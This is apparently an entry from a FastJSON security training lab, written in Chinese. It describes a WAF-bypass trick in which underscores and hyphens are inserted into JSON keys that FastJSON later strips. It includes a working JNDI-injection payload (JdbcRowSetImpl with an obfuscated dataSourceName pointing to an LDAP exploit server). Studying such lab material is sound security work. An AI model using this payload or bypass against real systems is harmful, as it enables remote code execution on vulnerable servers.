---
id: waf-underscore
title: _ 和 - 绕过
category: WAF 绕过技巧
navLabel: _和-绕过
navOrder: 27
learnOrder: 51
difficulty: 入门
affected: 原始场景
scenario: waf-underscore
businessEndpoint: /api/parse
businessField: prefs
summary: FastJSON 解析 JSON key 时会自动将 _ 和 - 替换为空。1.2.36+ 支持 _ 和 - 混合使用。
source: 1.0.0
versions: all
---

# _ 和 - 绕过

## 概述
FastJSON 解析 JSON key 时会自动将 _ 和 - 替换为空。1.2.36+ 支持 _ 和 - 混合使用。

## 场景信息
- 适用：1.2.36+
- 方式：字符替换

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "@type":"com.sun.rowset.JdbcRowSetImpl",
  "d_a_t_a_S_o_u_r_c_e_N_a_m_e":"ldap://127.0.0.1:1389/Exploit",
  "a-u-t-o-C-o-m-m-i-t":true
}
```

## 说明
本篇由 1.0.0 原项目场景「_ 和 - 绕过」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`waf-underscore`
- 默认端点：`/api/parse`
